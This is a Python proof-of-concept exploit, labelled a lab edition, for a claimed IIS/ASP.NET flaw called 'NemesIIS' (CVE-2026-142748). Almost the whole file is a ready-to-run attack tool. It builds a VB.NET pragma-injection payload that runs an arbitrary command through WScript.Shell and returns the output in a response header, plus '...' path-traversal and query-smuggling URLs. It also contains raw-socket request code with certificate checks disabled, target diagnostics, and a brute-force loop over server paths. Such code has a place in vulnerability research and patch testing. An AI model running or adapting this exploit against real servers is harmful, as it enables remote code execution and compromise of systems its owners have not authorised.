#!/usr/bin/env python3
"""
NemesIIS (CVE-2026-142748) PoC -- lab edition.

Chain: cookieless-token + stale-savedQuery query smuggle (Gadget B) to plant
`...` traversal segments, then the VB.NET `#ExternalSource` file-name injection
(Gadget C) to run code inside the IIS worker.

Prerequisites the TARGET must meet (see --diagnose):
  1. ASP.NET 4.x with legacy path handling: targetFramework < 4.6.2
     (otherwise `...` is never collapsed to `..` and there is no traversal)
  2. httpRuntime maxUrlLength large enough for the request (default 260 is too
     small for any carrier path; 4096 works)
  3. An unpatched System.Web (the Dec 2026 update adds SanitizePragmaFileName,
     which rejects the smart-quote / U+2028 pragma break)

Usage:
  python nemesiis_poc.py -t http://host:port --diagnose
  python nemesiis_poc.py -t http://host:port --cmd whoami
  python nemesiis_poc.py -t https://host --cmd "dir C:\\" --winsxs <dir>
"""
import argparse
import random
import socket
import ssl
import string
import sys
import urllib.parse

U2028 = "\u2028"
LQ, RQ = "\u201c", "\u201d"          # VB accepts typographic quotes as delimiters
MARKER_HEADER = "x-nemesiis-out"

DEFAULT_WINSXS = [
    # 2012 R2 in-box families
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9696.16561_none_22a60268a7161780",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9696.16561_none_daf8cb919299ee7a",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9680.16462_none_2197a952a8096c9d",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9664.16426_none_1d363a66af05244f",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9648.17035_none_18da414ab5fbd672",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9600.16384_none_1265bfaabed56d74",
    # modern update families (Server 2016+)
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14305.0_none_fcbb17e70d035e22",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15713.0_none_ed855a5f1b45acc8",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15744.161_none_9c8db9a4a9f36602",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15806.0_none_ef6ed2fb18694515",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15912.0_none_f151494915932ca3",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15920.100_none_e62aa92153a1f37b",
]


# --------------------------------------------------------------------------
# payload
# --------------------------------------------------------------------------

def build_payload(command: str) -> str:
    """Close #ExternalSource, break out of both pragma occurrences, run the command.

    `#If P=0` is true on the first (method-level) occurrence: it closes the
    containing Sub, opens a Shared Sub New that runs once per compilation and a
    stub Sub for the generated code to continue in. `#Const P=1` makes the
    second (class-level) occurrence skip the whole block, leaving a comment.
    """
    safe_cmd = command.replace('"', "").replace("\r", " ").replace("\n", " ")
    return (
        RQ + ",1)" + U2028
        + "#If P=0" + U2028
        + "End Sub" + U2028
        + "Shared Sub New" + U2028
        + "Dim r=HttpContext.Current.Response" + U2028
        + "r.AddHeader(" + LQ + "X-Nemesiis-Out" + RQ + ","
        + "CreateObject(" + LQ + "WScript.Shell" + RQ + ")"
        + ".Exec(" + LQ + safe_cmd + RQ + ").StdOut.ReadLine())" + U2028
        + "r.End" + U2028
        + "End Sub" + U2028
        + "Sub R(__ctrl)" + U2028
        + "#Const P=1" + U2028
        + "#End If" + U2028
        + "'"
    )


def build_path(payload: str, winsxs: str, dot: int, n_bs: int,
               s_len: int, uniq: str) -> str:
    enc = urllib.parse.quote(payload, safe=",()'_=&")
    return (
        "/(X(A))/" + uniq + ":" + enc
        + "/" + "/".join(["..."] * dot)
        + "/Windows/WinSxS/" + winsxs + "/default.aspx"
        + "/" + "s" * s_len
        + "/..?" + "\\.." * n_bs + "?x"
    )


def build_pad_path(payload: str, winsxs: str, dot: int, pad: int) -> str:
    """Gadget A only: >259 chars of padding forces the hand-rolled check."""
    enc = urllib.parse.quote(payload, safe=",()'_=&")
    return (
        "/(X(A))/" + enc
        + "/" + "A" * pad
        + "/" + "/".join(["..."] * dot)
        + "/Windows/WinSxS/" + winsxs + "/default.aspx"
    )


def build_colon_path(payload: str, carrier: str, dot: int = 3,
                     uniq: str = "x") -> str:
    """Method B: the colon, not padding, selects the hand-rolled check.

    `path.IndexOf(':', 2) > 0` sets pathTooLong=true, so the >259 padding
    requirement disappears and the chain loses the cookieless token, the
    `ssss` segment and the whole `\\..` query run.
    """
    enc = urllib.parse.quote(payload, safe=",()'_=&")
    return ("/" + uniq + ":" + enc
            + "/" + "/".join(["..."] * dot)
            + "/" + carrier.lstrip("/"))


# --------------------------------------------------------------------------
# transport
# --------------------------------------------------------------------------

class Target:
    def __init__(self, url: str, port_override=None):
        if "://" not in url:
            url = "http://" + url
        u = urllib.parse.urlsplit(url)
        self.tls = u.scheme == "https"
        self.host = u.hostname
        self.port = port_override or u.port or (443 if self.tls else 80)
        self.host_header = (self.host if self.port in (80, 443)
                            else "%s:%d" % (self.host, self.port))

    def get(self, path: str, timeout: float = 20.0):
        """Send the exact request-target; backslashes and a second '?' survive."""
        try:
            s = socket.create_connection((self.host, self.port), timeout=timeout)
            if self.tls:
                ctx = ssl.create_default_context()
                ctx.check_hostname = False
                ctx.verify_mode = ssl.CERT_NONE
                s = ctx.wrap_socket(s, server_hostname=self.host)
            s.settimeout(timeout)
            req = ("GET " + path + " HTTP/1.1\r\nHost: " + self.host_header +
                   "\r\nUser-Agent: Mozilla/5.0\r\nAccept: */*"
                   "\r\nConnection: close\r\n\r\n")
            s.sendall(req.encode("latin-1", "replace"))
            buf = bytearray()
            try:
                while True:
                    chunk = s.recv(65536)
                    if not chunk:
                        break
                    buf.extend(chunk)
            except socket.timeout:
                pass
            s.close()
            raw = bytes(buf)
        except OSError as exc:
            return {"status": 0, "reason": "conn-error: %s" % exc,
                    "headers": {}, "body": b"", "raw": b""}

        head, _, body = raw.partition(b"\r\n\r\n")
        lines = head.decode("latin-1", "replace").split("\r\n")
        first = lines[0].split(" ") if lines else []
        try:
            status = int(first[1])
        except (IndexError, ValueError):
            status = 0
        headers = {}
        for line in lines[1:]:
            if ":" in line:
                k, _, v = line.partition(":")
                headers[k.strip().lower()] = v.strip()
        return {"status": status, "headers": headers, "body": body,
                "raw": raw, "reason": lines[0] if lines else ""}


# --------------------------------------------------------------------------
# diagnostics
# --------------------------------------------------------------------------

def _seg_path(total: int, seglen: int = 200, leaf: str = "/Default.aspx") -> str:
    budget = max(1, total - len(leaf))
    segs = []
    while budget > 0:
        n = min(seglen, budget)
        segs.append("A" * n)
        budget -= n
    return "/" + "/".join(segs) + leaf


def measure_url_cap(t: Target) -> int:
    """Largest built path accepted before a hard 4xx wall; -1 if none."""
    candidates = list(range(200, 301, 4)) + list(range(320, 641, 20))
    best = -1
    for total in candidates:
        path = _seg_path(total)
        r = t.get(path)
        if r["status"] in (0, 400, 414, 431, 500, 503):
            break
        best = len(path)
    return best


def diagnose(t: Target, command: str):
    print("[*] target %s:%d (%s)" % (t.host, t.port,
                                     "TLS" if t.tls else "plain"))
    r = t.get("/")
    print("[*] baseline /            -> %d  server=%s" %
          (r["status"], r["headers"].get("server", "?")))
    print("[*] x-aspnet-version      -> %s" %
          r["headers"].get("x-aspnet-version", "absent"))

    r = t.get("/a/..?q=1")
    reduced = "yes" if r["status"] == 200 else "no (%d)" % r["status"]
    print("[*] stale-query reduce    -> %s" % reduced)

    cap = measure_url_cap(t)
    print("[*] url cap (segments<=200) -> %s" % (cap if cap > 0 else "unknown"))

    payload = build_payload(command)
    chain = build_path(payload, DEFAULT_WINSXS[0], dot=7, n_bs=14,
                       s_len=41, uniq="ABCDEF")
    print("[*] chain length          -> %d bytes" % len(chain))
    if cap > 0 and len(chain) > cap:
        print("    [!] over cap: raise httpRuntime maxUrlLength (>=4096)")
    print("[*] payload encoded       -> %d bytes"
          % len(urllib.parse.quote(payload, safe=",()'_=&")))
    print()
    print("Requirements for a hit:")
    print("  1. <compilation targetFramework='4.5'> or lower  (legacy path collapse)")
    print("  2. <httpRuntime maxUrlLength='4096' maxQueryStringLength='4096' />")
    print("  3. System.Web without SanitizePragmaFileName (pre-Dec-2026 build)")
    print("  4. a real .aspx carrier under C:\\Windows\\WinSxS\\<winsxs>\\")


# --------------------------------------------------------------------------
# exploit
# --------------------------------------------------------------------------

def uniq(n=6):
    return "".join(random.choices(string.ascii_letters, k=n))


def run(t: Target, command: str, winsxs_list, dots, n_bs_list,
        s_len, method, verbose):
    payload = build_payload(command)
    print("[*] command: %s" % command)
    print("[*] method : %s" % method)
    print("[*] payload: %d bytes encoded"
          % len(urllib.parse.quote(payload, safe=",()'_=&")))

    for winsxs in winsxs_list:
        short = ("%s/%s" % (winsxs.split("_")[4] if "_" in winsxs else "?",
                            winsxs[:5]))
        paths = []
        if method == "pad":
            for dot in dots:
                paths.append(("pad d=%d" % dot,
                              build_pad_path(payload, winsxs, dot, 241)))
        elif method == "b":
            for dot in dots:
                paths.append(("colon d=%d" % dot,
                              build_colon_path(payload, winsxs, dot)))
        else:
            for dot in dots:
                for n in n_bs_list:
                    paths.append(("d=%d n=%d" % (dot, n),
                                  build_path(payload, winsxs, dot, n,
                                             s_len, uniq())))

        for label, path in paths:
            r = t.get(path)
            out = r["headers"].get(MARKER_HEADER)
            print("  %-24s %-12s len=%-4d -> %d%s"
                  % (short, label, len(path), r["status"],
                     "  <<< EXECUTED" if out else ""))
            if out:
                print("\n[+] command output: %s\n" % out)
                return 0
            if verbose and r["status"] in (400, 500):
                print("      %s" % r["reason"])

    print("\n[-] no marker. run --diagnose and check the four requirements.")
    return 3


def explain(command: str = "whoami"):
    """Show why a given cap can or cannot carry the chain."""
    enc = urllib.parse.quote(build_payload(command), safe=",()'_=&")
    overhead = {
        "(X(A))/ + uniq + ':'": 15,
        "/... x dot (dot=7)": 28,
        "/Windows/WinSxS/": 16,
        "<winsxs name>": 70,
        "/default.aspx": 13,
        "/ + sss + /..?": 47,
        "\\.. x 14": 42,
        "?x": 2,
    }
    fixed_a = sum(overhead.values())
    print("Method A (cookieless + padding-era chain)")
    for k, v in overhead.items():
        print("  %-28s %4d" % (k, v))
    print("  %-28s %4d" % ("payload (percent-encoded)", len(enc)))
    print("  %-28s %4d" % ("TOTAL", fixed_a + len(enc)))
    print()
    fixed_b = 15 + 12 + 13          # /x: + ':' , /... x3 , /Default.aspx
    print("Method B (colon branch, webroot carrier, no cookieless)")
    print("  fixed overhead               %4d" % fixed_b)
    print("  payload                      %4d" % len(enc))
    print("  TOTAL                        %4d" % (fixed_b + len(enc)))
    print()
    print("Minimum payload that can still compile in both #ExternalSource")
    print("positions (dual-occurrence bracket) is ~200 bytes, so no method")
    print("fits a 258-byte cap. Raise maxUrlLength to 4096.")
    print()
    print("Minimum viable cap for Method B : %d" % (fixed_b + 200))
    print("Minimum viable cap for Method A : %d" % (fixed_a + 200))


def main():
    ap = argparse.ArgumentParser(description="NemesIIS lab PoC")
    ap.add_argument("-t", "--target", required=True)
    ap.add_argument("-p", "--port", type=int, default=None)
    ap.add_argument("--cmd", default="whoami")
    ap.add_argument("--winsxs", action="append", default=[])
    ap.add_argument("--dot", default="5,6,7,8,9")
    ap.add_argument("--nbs", default="10,12,14,16")
    ap.add_argument("--slen", type=int, default=41)
    ap.add_argument("--method", choices=("a", "b", "pad"), default="a",
                    help="a = cookieless chain, b = colon branch (short), "
                         "pad = Gadget A padding")
    ap.add_argument("--carrier", action="append", default=[],
                    help="Method B carriers, e.g. Default.aspx or a WinSxS path")
    ap.add_argument("--diagnose", action="store_true")
    ap.add_argument("--explain", action="store_true",
                    help="print the length arithmetic for both methods")
    ap.add_argument("-v", "--verbose", action="store_true")
    args = ap.parse_args()

    if args.explain:
        explain(args.cmd)
        return 0

    t = Target(args.target, args.port)
    if args.diagnose:
        diagnose(t, args.cmd)
        return 0

    winsxs = []
    for item in args.winsxs:
        winsxs.extend(x.strip() for x in item.split(",") if x.strip())
    if not winsxs:
        winsxs = DEFAULT_WINSXS

    if args.method == "b":
        carriers = []
        for item in args.carrier:
            carriers.extend(x.strip() for x in item.split(",") if x.strip())
        if not carriers:
            carriers = ["Default.aspx", "default.aspx", "iisstart.htm"]
        winsxs = carriers

    dots = [int(x) for x in args.dot.split(",") if x.strip()]
    nbs = [int(x) for x in args.nbs.split(",") if x.strip()]
    return run(t, args.cmd, winsxs, dots, nbs, args.slen, args.method,
               args.verbose)


if __name__ == "__main__":
    sys.exit(main())
